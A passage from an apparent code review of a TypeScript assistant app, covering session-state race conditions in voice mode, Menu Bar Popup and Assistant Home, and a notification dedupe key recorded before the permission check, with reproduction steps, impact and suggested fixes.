  4. **`AppNotificationManager.deliver` records `dedupeKey` before checking permission/support (`notifications.ts:241–258`)**:
     `this.rememberDedupeKey(input.dedupeKey)` is called at line 245 *before* `const support = await this.getDeliverySupport()`. When `support.ok` is `false` (e.g., `permissionStatus === 'default'`), the notification is not shown, yet `dedupeKey` is permanently added to `this.sentKeys`, suppressing that notification even after the user grants permission.
- **Trigger / Reproduction Scenario**:
  1. In Gemini Live voice mode on Assistant Home, ask to start a new conversation when the initial turn fails or before `activeSession` state settles: voice mode abruptly disconnects.
  2. In `MenuBarPopupApp`, click Stop and immediately send a new message: `sessions.sendMessage` fails with `"Session is already generating a response"`.
  3. Switch Talk sessions in Assistant Home while a turn is streaming: the old session's streaming bubble remains visible.
- **Impact**:
  Unexpected voice-session disconnections, premature composer unlock in Menu Bar Popup, cross-session streaming UI contamination in Assistant Home, and dropped notifications after permission grant.
- **Suggested Fix**:
  1. In `useVoiceMode.ts`, keep `adoptSurfaceChangesRef.current = true` until `options.surfaceKey === created.surfaceKey` is observed in the effect, and only switch views in `App.tsx` after `createSession` succeeds.
  2. Keep `isGenerating: true` on `generation_stopping` in `useTalkSession.ts`.
  3. In `useGlobalChatSession.ts`, update `sessionIdRef.current` synchronously and reset `setStreamingContent(null)` and `setLiveActivity(null)` inside `applyDetail()`.
  4. In `AppNotificationManager.deliver()`, call `this.rememberDedupeKey(input.dedupeKey)` only after `support.ok` is confirmed and `showNotification()` succeeds.
